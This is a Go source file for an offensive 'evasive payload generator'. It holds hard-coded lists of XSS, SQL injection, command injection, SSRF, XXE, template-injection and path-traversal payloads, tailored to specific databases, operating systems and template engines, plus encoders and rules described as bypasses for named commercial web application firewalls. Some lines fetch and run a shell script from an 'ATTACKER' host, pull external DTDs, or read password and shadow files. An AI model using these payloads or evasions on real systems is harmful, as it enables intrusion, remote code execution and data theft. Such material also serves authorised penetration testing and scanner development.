package stealth

import (
	"encoding/base64"
	"fmt"
	"html"
	"net/url"
	"strings"
)

type EvasivePayloadGenerator struct {
	Techniques []EvasionTechnique
	Encoders   map[string]PayloadEncoder
}

type EvasionTechnique struct {
	Name        string
	Category    string
	Description string
	Payloads    []string
	Encodings   []string
	WAFBypass   []string
}

type PayloadEncoder struct {
	Name   string
	Encode func(string) string
	Decode func(string) string
}

type EvasivePayload struct {
	Original  string
	Encoded   string
	Technique string
	Category  string
	Encoding  string
	WAFBypass []string
	Severity  string
	Context   string
}

func NewEvasivePayloadGenerator() *EvasivePayloadGenerator {
	epg := &EvasivePayloadGenerator{
		Encoders: map[string]PayloadEncoder{
			"url": {
				Name:   "url",
				Encode: func(s string) string { return url.QueryEscape(s) },
				Decode: func(s string) string { v, _ := url.QueryUnescape(s); return v },
			},
			"double_url": {
				Name:   "double_url",
				Encode: func(s string) string { return url.QueryEscape(url.QueryEscape(s)) },
				Decode: func(s string) string { v, _ := url.QueryUnescape(s); v2, _ := url.QueryUnescape(v); return v2 },
			},
			"html": {
				Name:   "html",
				Encode: func(s string) string { return html.EscapeString(s) },
				Decode: func(s string) string { return html.UnescapeString(s) },
			},
			"unicode": {
				Name: "unicode",
				Encode: func(s string) string {
					var b strings.Builder
					for _, r := range s {
						if r > 127 || r == '<' || r == '>' || r == '\'' || r == '"' {
							fmt.Fprintf(&b, "\\u%04x", r)
						} else {
							b.WriteRune(r)
						}
					}
					return b.String()
				},
				Decode: func(s string) string { return s },
			},
			"hex": {
				Name: "hex",
				Encode: func(s string) string {
					var b strings.Builder
					for _, c := range []byte(s) {
						fmt.Fprintf(&b, "\\x%02x", c)
					}
					return b.String()
				},
				Decode: func(s string) string { return s },
			},
			"base64": {
				Name:   "base64",
				Encode: func(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) },
				Decode: func(s string) string { v, _ := base64.StdEncoding.DecodeString(s); return string(v) },
			},
			"utf7": {
				Name: "utf7",
				Encode: func(s string) string {
					r := strings.NewReplacer("<", "+ADw-", ">", "+AD4-", "\"", "+ACI-", "'", "+ACc-")
					return r.Replace(s)
				},
				Decode: func(s string) string { return s },
			},
			"utf16": {
				Name: "utf16",
				Encode: func(s string) string {
					var b strings.Builder
					for _, r := range s {
						fmt.Fprintf(&b, "%%u%04X", r)
					}
					return b.String()
				},
				Decode: func(s string) string { return s },
			},
		},
	}
	epg.loadTechniques()
	return epg
}

func (epg *EvasivePayloadGenerator) loadTechniques() {
	epg.Techniques = []EvasionTechnique{
		{Name: "xss-basic", Category: "xss", Description: "Basic XSS vectors", Payloads: xssBasicPayloads()},
		{Name: "xss-evasion", Category: "xss", Description: "WAF-evasive XSS", Payloads: xssEvasionPayloads()},
		{Name: "sqli-basic", Category: "sqli", Description: "Basic SQL injection", Payloads: sqliBasicPayloads()},
		{Name: "sqli-evasion", Category: "sqli", Description: "WAF-evasive SQLi", Payloads: sqliEvasionPayloads()},
		{Name: "cmdi-basic", Category: "cmdi", Description: "Command injection", Payloads: cmdiPayloads()},
		{Name: "ssrf-basic", Category: "ssrf", Description: "SSRF vectors", Payloads: ssrfPayloads()},
		{Name: "xxe-basic", Category: "xxe", Description: "XXE vectors", Payloads: xxePayloads()},
		{Name: "ssti-basic", Category: "ssti", Description: "SSTI vectors", Payloads: sstiPayloads()},
		{Name: "path-traversal", Category: "path_traversal", Description: "Path traversal", Payloads: pathTraversalPayloads()},
	}
}

func xssBasicPayloads() []string {
	return []string{
		`<script>alert(1)</script>`,
		`<img src=x onerror=alert(1)>`,
		`<svg onload=alert(1)>`,
		`<body onload=alert(1)>`,
		`<input onfocus=alert(1) autofocus>`,
		`<marquee onstart=alert(1)>`,
		`<details open ontoggle=alert(1)>`,
		`<video><source onerror=alert(1)>`,
		`<audio src=x onerror=alert(1)>`,
		`javascript:alert(1)`,
		`<a href="javascript:alert(1)">click</a>`,
		`<iframe src="javascript:alert(1)">`,
	}
}

func xssEvasionPayloads() []string {
	return []string{
		`<ScRiPt>alert(1)</ScRiPt>`,
		`<scr\x00ipt>alert(1)</script>`,
		`<svg/onload=alert(1)>`,
		`<img src=x onerror=alert&#40;1&#41;>`,
		"<img src=x onerror=`alert(1)`>",
		`<svg><script>alert&#40;1&#41;</script>`,
		`<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>`,
		`<img src=x onerror=\u0061lert(1)>`,
		`<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>`,
		"<img src=x onerror=eval(atob('YWxlcnQoMSk='))>",
		`<svg><animate onbegin=alert(1) attributeName=x>`,
		`<div style="width:expression(alert(1))">`,
		`<img src="x" onerror="top['al'+'ert'](1)">`,
		`<svg><set onbegin='alert(1)' attributename=x>`,
		`<form><button formaction=javascript:alert(1)>X`,
		`<x contenteditable onblur=alert(1)>lose focus</x>`,
		`<style>@keyframes x{}</style><xss style="animation-name:x" onanimationend="alert(1)">`,
		`<object data="data:text/html,<script>alert(1)</script>">`,
	}
}

func sqliBasicPayloads() []string {
	return []string{
		`' OR '1'='1`,
		`' OR 1=1--`,
		`" OR 1=1--`,
		`' UNION SELECT NULL,NULL--`,
		`1' AND 1=1--`,
		`1' AND 1=2--`,
		`' AND SLEEP(5)--`,
		`' AND BENCHMARK(10000000,SHA1('test'))--`,
		`'; DROP TABLE users;--`,
		`1' ORDER BY 1--`,
		`' UNION SELECT username,password FROM users--`,
		`admin'--`,
	}
}

func sqliEvasionPayloads() []string {
	return []string{
		`'/**/OR/**/1=1--`,
		`' oR 1=1--`,
		`'%20OR%201=1--`,
		`' /*!50000OR*/ 1=1--`,
		"' OR 1=1--\t",
		`' OR 0x31=0x31--`,
		`' OR CHAR(49)=CHAR(49)--`,
		`' OR 1<2--`,
		`'||'1'='1`,
		`' UN/**/ION SEL/**/ECT NULL--`,
		`' UNION%0ASELECT%0ANULL--`,
		`' /*!UNION*/ /*!SELECT*/ NULL--`,
		`' UniOn SeLeCt NULL--`,
		`'+OR+'1'='1`,
		`'%09OR%091=1--`,
		`' OR 1 LIKE 1--`,
		`' OR 1 BETWEEN 0 AND 2--`,
		`' OR 1 IN (1)--`,
		`' OR 1 REGEXP 1--`,
		`'||1#`,
	}
}

func cmdiPayloads() []string {
	return []string{
		"; id",
		"| id",
		"|| id",
		"& id",
		"&& id",
		"`id`",
		"$(id)",
		"\nid",
		"; cat /etc/passwd",
		"| cat /etc/passwd",
		"; whoami",
		"| whoami",
		"${IFS}id",
		";{id,}",
		";\tid",
		"; w${IFS}ho${IFS}am${IFS}i",
		`; /???/??t /???/p??s??`,
		"; cat$IFS/etc$IFS/passwd",
		"& dir",
		"& type C:\\Windows\\System32\\drivers\\etc\\hosts",
		"| net user",
		"& whoami /all",
		"| powershell -c id",
	}
}

func ssrfPayloads() []string {
	return []string{
		"http://127.0.0.1",
		"http://localhost",
		"http://0.0.0.0",
		"http://[::1]",
		"http://0x7f000001",
		"http://2130706433",
		"http://017700000001",
		"http://0177.0.0.1",
		"http://0x7f.0x0.0x0.0x1",
		"http://127.1",
		"http://127.0.1",
		"http://169.254.169.254/latest/meta-data/",
		"http://metadata.google.internal/computeMetadata/v1/",
		"http://169.254.169.254/metadata/v1/",
		"http://100.100.100.200/latest/meta-data/",
		"gopher://127.0.0.1:25/_HELO",
		"dict://127.0.0.1:11211/stat",
		"file:///etc/passwd",
		"http://[0:0:0:0:0:ffff:127.0.0.1]",
		"http://127.0.0.1.nip.io",
		"http://spoofed.burpcollaborator.net",
		"http://0/",
	}
}

func xxePayloads() []string {
	return []string{
		`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`,
		`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><foo>&xxe;</foo>`,
		`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://ATTACKER/xxe">]><foo>&xxe;</foo>`,
		`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % dtd SYSTEM "http://ATTACKER/evil.dtd">%dtd;]><foo>&xxe;</foo>`,
		`<?xml version="1.0" encoding="UTF-7"?>+ADw-!DOCTYPE foo +AFs-+ADw-!ENTITY xxe SYSTEM +ACI-file:///etc/passwd+ACI-+AD4-+AF0-+AD4-+ADw-foo+AD4-+ACY-xxe;+ADw-/foo+AD4-`,
		`<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>`,
		`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><foo>&xxe;</foo>`,
		`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>`,
	}
}

func sstiPayloads() []string {
	return []string{
		`{{7*7}}`,
		`${7*7}`,
		`<%= 7*7 %>`,
		`#{7*7}`,
		`*{7*7}`,
		`{{config}}`,
		`{{self.__class__.__mro__}}`,
		`{{''.__class__.__mro__[2].__subclasses__()}}`,
		`{{config.items()}}`,
		`{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}`,
		`${T(java.lang.Runtime).getRuntime().exec('id')}`,
		`<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`,
		`#set($x='')+#set($rt=$x.class.forName('java.lang.Runtime'))+#set($chr=$x.class.forName('java.lang.Character'))+${rt.getRuntime().exec('id')}`,
		`{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}`,
		`<%=system('id')%>`,
		`{{.__class__.__bases__[0].__subclasses__()}}`,
	}
}

func pathTraversalPayloads() []string {
	return []string{
		`../../../etc/passwd`,
		`..%2f..%2f..%2fetc%2fpasswd`,
		`..%252f..%252f..%252fetc%252fpasswd`,
		`....//....//....//etc/passwd`,
		`..%c0%af..%c0%af..%c0%afetc/passwd`,
		`..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc/passwd`,
		`..%00/..%00/..%00/etc/passwd`,
		`..\..\..\windows\system32\drivers\etc\hosts`,
		`..%5c..%5c..%5cwindows%5csystem32%5cdrivers%5cetc%5chosts`,
		`..%255c..%255c..%255cwindows%255csystem32%255cdrivers%255cetc%255chosts`,
		`/etc/passwd`,
		`/etc/shadow`,
		`C:\Windows\System32\drivers\etc\hosts`,
		`..\/..\/..\/etc/passwd`,
		`%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd`,
		`..%c1%1c..%c1%1c..%c1%1cetc%c1%1cpasswd`,
		`/..%252f..%252f..%252fetc/passwd`,
	}
}

func (epg *EvasivePayloadGenerator) GenerateXSS(context string) []EvasivePayload {
	var payloads []EvasivePayload
	var templates []string

	switch context {
	case "attribute":
		templates = []string{
			`" onmouseover="alert(1)`,
			`' onfocus='alert(1)' autofocus='`,
			`" onfocus="alert(1)" autofocus="`,
			`" onmouseover=alert(1) x="`,
			`" style="background:url(javascript:alert(1))`,
		}
	case "script":
		templates = []string{
			`';alert(1);//`,
			`\';alert(1);//`,
			`</script><script>alert(1)</script>`,
			`"-alert(1)-"`,
			`\"-alert(1)//`,
		}
	case "url":
		templates = []string{
			`javascript:alert(1)`,
			`data:text/html,<script>alert(1)</script>`,
			`javascript:alert(1)//`,
			`JaVaScRiPt:alert(1)`,
			`java%0ascript:alert(1)`,
		}
	case "style":
		templates = []string{
			`expression(alert(1))`,
			`</style><script>alert(1)</script>`,
			`url(javascript:alert(1))`,
			`behavior:url(#default#time2)`,
		}
	case "event_handler":
		templates = []string{
			`alert(1)`,
			`alert(document.cookie)`,
			`eval(atob('YWxlcnQoMSk='))`,
			`this['al'+'ert'](1)`,
			`window['alert'](1)`,
			`top.alert(1)`,
		}
	default: // tag context
		templates = append(xssBasicPayloads(), xssEvasionPayloads()...)
	}

	for _, t := range templates {
		payloads = append(payloads, EvasivePayload{
			Original:  t,
			Encoded:   t,
			Technique: "xss-" + context,
			Category:  "xss",
			Encoding:  "none",
			Severity:  "high",
			Context:   context,
		})
	}
	return payloads
}

func (epg *EvasivePayloadGenerator) GenerateSQLi(dbType string) []EvasivePayload {
	var payloads []EvasivePayload
	base := append(sqliBasicPayloads(), sqliEvasionPayloads()...)

	var dbSpecific []string
	switch dbType {
	case "mysql":
		dbSpecific = []string{
			`' OR 1=1#`,
			`' UNION SELECT @@version,NULL#`,
			`' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))#`,
			`' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--`,
			`' AND IF(1=1,SLEEP(5),0)--`,
		}
	case "postgres":
		dbSpecific = []string{
			`' OR 1=1;--`,
			`' UNION SELECT version(),NULL--`,
			`'; COPY (SELECT '') TO PROGRAM 'id'--`,
			`' AND 1=CAST((SELECT version()) AS INT)--`,
			`' AND (SELECT pg_sleep(5))--`,
		}
	case "mssql":
		dbSpecific = []string{
			`' OR 1=1;--`,
			`' UNION SELECT @@version,NULL--`,
			`'; EXEC xp_cmdshell('whoami');--`,
			`' AND 1=CONVERT(INT,(SELECT @@version))--`,
			`'; WAITFOR DELAY '0:0:5';--`,
			`' UNION SELECT name,NULL FROM master..sysdatabases--`,
		}
	case "oracle":
		dbSpecific = []string{
			`' OR 1=1--`,
			`' UNION SELECT banner,NULL FROM v$version--`,
			`' AND 1=utl_inaddr.get_host_address((SELECT banner FROM v$version WHERE ROWNUM=1))--`,
			`' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--`,
			`' UNION SELECT username,password FROM all_users--`,
		}
	case "sqlite":
		dbSpecific = []string{
			`' OR 1=1--`,
			`' UNION SELECT sqlite_version(),NULL--`,
			`' UNION SELECT sql,NULL FROM sqlite_master--`,
			`' UNION SELECT name,NULL FROM sqlite_master WHERE type='table'--`,
			`' AND CASE WHEN 1=1 THEN randomblob(100000000) ELSE 0 END--`,
		}
	}

	all := append(base, dbSpecific...)
	for _, p := range all {
		payloads = append(payloads, EvasivePayload{
			Original:  p,
			Encoded:   p,
			Technique: "sqli-" + dbType,
			Category:  "sqli",
			Encoding:  "none",
			Severity:  "critical",
			Context:   dbType,
		})
	}
	return payloads
}

func (epg *EvasivePayloadGenerator) GenerateCMDi(osType string) []EvasivePayload {
	var payloads []EvasivePayload
	base := cmdiPayloads()

	var osSpecific []string
	switch osType {
	case "windows":
		osSpecific = []string{
			"& dir C:\\",
			"| type C:\\Windows\\win.ini",
			"& net user",
			"& whoami /all",
			"| powershell -enc BASE64_HERE",
			"& cmd /c dir",
			"| cmd.exe /c whoami",
			"& set",
			"| systeminfo",
		}
	default: // linux
		osSpecific = []string{
			"; cat /etc/passwd",
			"| cat /etc/shadow",
			"`uname -a`",
			"$(uname -a)",
			"; curl http://ATTACKER/shell.sh|bash",
			"; /bin/bash -c 'id'",
			";\tcat\t/etc/passwd",
			"; cat${IFS}/etc/passwd",
			";\x09cat\x09/etc/passwd",
		}
	}

	all := append(base, osSpecific...)
	for _, p := range all {
		payloads = append(payloads, EvasivePayload{
			Original:  p,
			Encoded:   p,
			Technique: "cmdi-" + osType,
			Category:  "cmdi",
			Encoding:  "none",
			Severity:  "critical",
			Context:   osType,
		})
	}
	return payloads
}

func (epg *EvasivePayloadGenerator) GenerateSSRF() []EvasivePayload {
	var payloads []EvasivePayload
	for _, p := range ssrfPayloads() {
		payloads = append(payloads, EvasivePayload{
			Original:  p,
			Encoded:   p,
			Technique: "ssrf-evasion",
			Category:  "ssrf",
			Encoding:  "none",
			Severity:  "high",
			Context:   "url",
		})
	}
	return payloads
}

func (epg *EvasivePayloadGenerator) GenerateXXE() []EvasivePayload {
	var payloads []EvasivePayload
	for _, p := range xxePayloads() {
		payloads = append(payloads, EvasivePayload{
			Original:  p,
			Encoded:   p,
			Technique: "xxe-evasion",
			Category:  "xxe",
			Encoding:  "none",
			Severity:  "critical",
			Context:   "xml",
		})
	}
	return payloads
}

func (epg *EvasivePayloadGenerator) GenerateSSTI(engine string) []EvasivePayload {
	var payloads []EvasivePayload
	base := sstiPayloads()

	var engineSpecific []string
	switch engine {
	case "jinja2":
		engineSpecific = []string{
			`{{config.__class__.__init__.__globals__['os'].popen('id').read()}}`,
			`{{lipsum.__globals__["os"].popen("id").read()}}`,
			`{{cycler.__init__.__globals__.os.popen('id').read()}}`,
			`{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{ c.__init__.__globals__['sys'].modules['os'].popen('id').read() }}{% endif %}{% endfor %}`,
		}
	case "twig":
		engineSpecific = []string{
			`{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`,
			`{{['id']|filter('system')}}`,
			`{{app.request.server.all|join(',')}}`,
		}
	case "freemarker":
		engineSpecific = []string{
			`<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`,
			`[#assign ex='freemarker.template.utility.Execute'?new()]${ex('id')}`,
			`${"freemarker.template.utility.Execute"?new()("id")}`,
		}
	case "erb":
		engineSpecific = []string{
			`<%= system('id') %>`,
			`<%= ` + "`id`" + ` %>`,
			`<%= IO.popen('id').readlines() %>`,
		}
	case "pug":
		engineSpecific = []string{
			`#{global.process.mainModule.require('child_process').execSync('id')}`,
		}
	case "mako":
		engineSpecific = []string{
			`${__import__("os").popen("id").read()}`,
			`<%import os;x=os.popen('id').read()%>${x}`,
		}
	case "velocity":
		engineSpecific = []string{
			`#set($x='')##$x.class.forName('java.lang.Runtime').getRuntime().exec('id')`,
			`#set($str=$class.inspect("java.lang.String").type)#set($chr=$class.inspect("java.lang.Character").type)$str.valueOf($chr.toChars(105))`,
		}
	}

	all := append(base, engineSpecific...)
	for _, p := range all {
		payloads = append(payloads, EvasivePayload{
			Original:  p,
			Encoded:   p,
			Technique: "ssti-" + engine,
			Category:  "ssti",
			Encoding:  "none",
			Severity:  "critical",
			Context:   engine,
		})
	}
	return payloads
}

func (epg *EvasivePayloadGenerator) GeneratePathTraversal() []EvasivePayload {
	var payloads []EvasivePayload
	for _, p := range pathTraversalPayloads() {
		payloads = append(payloads, EvasivePayload{
			Original:  p,
			Encoded:   p,
			Technique: "path-traversal",
			Category:  "path_traversal",
			Encoding:  "none",
			Severity:  "high",
			Context:   "file_path",
		})
	}
	return payloads
}

func (epg *EvasivePayloadGenerator) ApplyEncoding(payload string, encoding string) string {
	enc, ok := epg.Encoders[encoding]
	if !ok {
		return payload
	}
	return enc.Encode(payload)
}

func (epg *EvasivePayloadGenerator) ApplyWAFBypass(payload string, wafType string) []string {
	var results []string

	switch wafType {
	case "cloudflare":
		results = append(results,
			strings.ReplaceAll(payload, " ", "/**/"),
			strings.ReplaceAll(payload, "SELECT", "SeLeCt"),
			strings.ReplaceAll(payload, "UNION", "UnIoN"),
			strings.ReplaceAll(payload, " ", "%09"),
			strings.ReplaceAll(payload, "OR", "||"),
		)
	case "akamai":
		results = append(results,
			strings.ReplaceAll(payload, " ", "%0a"),
			strings.ReplaceAll(payload, "'", "%27"),
			strings.ReplaceAll(payload, "SELECT", "/*!50000SELECT*/"),
			strings.ReplaceAll(payload, "UNION", "/*!50000UNION*/"),
		)
	case "modsecurity":
		results = append(results,
			strings.ReplaceAll(payload, " ", "/**/"),
			strings.ReplaceAll(payload, "=", " LIKE "),
			strings.ReplaceAll(payload, "OR", "||"),
			url.QueryEscape(payload),
		)
	case "f5":
		results = append(results,
			strings.ReplaceAll(payload, " ", "%20"),
			strings.ReplaceAll(payload, "'", "\\'"),
			strings.ReplaceAll(payload, "SELECT", "sElEcT"),
		)
	case "imperva":
		results = append(results,
			strings.ReplaceAll(payload, " ", "/**/"),
			strings.ReplaceAll(payload, "UNION", "UNI"+"ON"),
			strings.ReplaceAll(payload, "SELECT", "SE"+"LECT"),
			strings.ReplaceAll(payload, "--", "#"),
		)
	case "barracuda":
		results = append(results,
			strings.ReplaceAll(payload, " ", "%09"),
			strings.ReplaceAll(payload, "1=1", "1<2"),
			strings.ReplaceAll(payload, "OR", "||"),
		)
	case "sucuri":
		results = append(results,
			strings.ReplaceAll(payload, " ", "/**/"),
			strings.ReplaceAll(payload, "UNION", "un/**/ion"),
			strings.ReplaceAll(payload, "SELECT", "sel/**/ect"),
		)
	case "aws_waf":
		results = append(results,
			strings.ReplaceAll(payload, " ", "%0b"),
			url.QueryEscape(url.QueryEscape(payload)),
			strings.ReplaceAll(payload, "SELECT", "/*!SELECT*/"),
		)
	default:
		results = append(results, payload)
	}

	return results
}
